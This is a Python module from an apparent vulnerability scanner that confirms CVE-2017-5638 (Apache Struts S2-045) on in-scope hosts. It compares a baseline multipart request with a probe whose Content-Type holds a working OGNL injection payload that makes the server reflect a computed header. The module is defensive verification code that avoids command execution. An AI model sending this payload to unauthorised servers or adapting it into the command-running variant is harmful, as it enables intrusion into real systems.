"""CVE-2017-5638 Apache Struts 2 (S2-045) Content-Type OGNL — confirmation only.

Pilot module: NOT wired into CHECK_FUNCS or any route.

Proves: the Jakarta multipart parser evaluates the Content-Type value as an
OGNL expression, shown by a benign arithmetic marker header appearing only on
the mutated request.

Deliberately does NOT: execute commands, touch the filesystem, add a #cmd
header, spawn a process, read a response body beyond the marker comparison, or
send more than one baseline and one probe request.
"""
from __future__ import annotations

from dataclasses import replace

MARKER = "X-Udjat-Struts"
LEFT, RIGHT = 31, 97
BOUNDARY = "UdjatPilotBoundary"
BODY = (f"--{BOUNDARY}\r\n"
        'Content-Disposition: form-data; name="udjat"\r\n\r\n'
        "pilot\r\n"
        f"--{BOUNDARY}--\r\n").encode()
BASELINE_CT = f"multipart/form-data; boundary={BOUNDARY}"
# Arithmetic + response-header only. No command, no runtime call: the marker is
# the product, so a reflected header proves evaluation without side effects.
PROBE_CT = ("%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']"
            f".addHeader('{MARKER}','{LEFT * RIGHT}')}}.multipart/form-data")


def _checks():
    from app import checks
    return checks


def _result(finding: dict, verdict: str, summary: str, exchanges, evidence: str = ""):
    c = _checks()
    tail = exchanges[-1] if exchanges else None
    return replace(
        c.CheckResult(verdict, summary, evidence, finding["hostname"], c._now()),
        request_line=tail.request_line if tail else "",
        response_excerpt=tail.response_excerpt if tail else "")


def check_struts_s2045(finding: dict, inputs: dict, project):
    c = _checks()
    url = (inputs.get("url") or f"https://{finding['hostname']}/").strip()
    try:
        c._checked_host(url, project, finding["hostname"])
    except PermissionError as exc:
        return c.CheckResult("error", f"scope refusal: {exc}", "",
                             finding["hostname"], c._now())
    except ValueError as exc:
        return c.CheckResult("error", f"bad URL: {exc}", "",
                             finding["hostname"], c._now())

    exchanges: list = []
    try:
        base_code, base_hdrs, _ = c._http(
            "POST", url, headers={"Content-Type": BASELINE_CT}, body=BODY,
            follow_redirects=False, capture=exchanges)
        probe_code, probe_hdrs, _ = c._http(
            "POST", url, headers={"Content-Type": PROBE_CT}, body=BODY,
            follow_redirects=False, capture=exchanges)
    except (OSError, ValueError, TimeoutError) as exc:
        return _result(finding, "error", f"request failed: {exc}", exchanges)

    expected = str(LEFT * RIGHT)
    marker = (probe_hdrs.get(MARKER.lower(), "") or "").strip()
    base_marker = (base_hdrs.get(MARKER.lower(), "") or "").strip()
    evidence = (f"baseline multipart -> {base_code} (marker={base_marker or 'absent'}); "
                f"expression Content-Type -> {probe_code} "
                f"({MARKER}={marker or 'absent'}, expected {expected})")

    if marker == expected and base_marker != expected:
        return _result(finding, "confirmed",
                       f"Content-Type was evaluated as an OGNL expression — "
                       f"the response carried {MARKER}: {expected} only on the "
                       "mutated request",
                       exchanges, evidence)
    if marker == expected and base_marker == expected:
        return _result(finding, "inconclusive",
                       f"{MARKER} appears on the plain multipart request as well — "
                       "an intermediary or template echoes it, so evaluation is "
                       "not proven",
                       exchanges, evidence)
    if marker and marker != expected:
        return _result(finding, "inconclusive",
                       f"{MARKER} came back as {marker!r}, not the computed "
                       "product — probably an intermediary, not evaluation",
                       exchanges, evidence)
    if probe_code < 500 and base_code < 500:
        return _result(finding, "not_found",
                       "no marker header and no parser exception on either "
                       "request — the header is not evaluated",
                       exchanges, evidence)
    return _result(finding, "inconclusive",
                   "a server error appeared without the computed marker — "
                   "cannot separate a fixed parser from an unrelated failure",
                   exchanges, evidence)
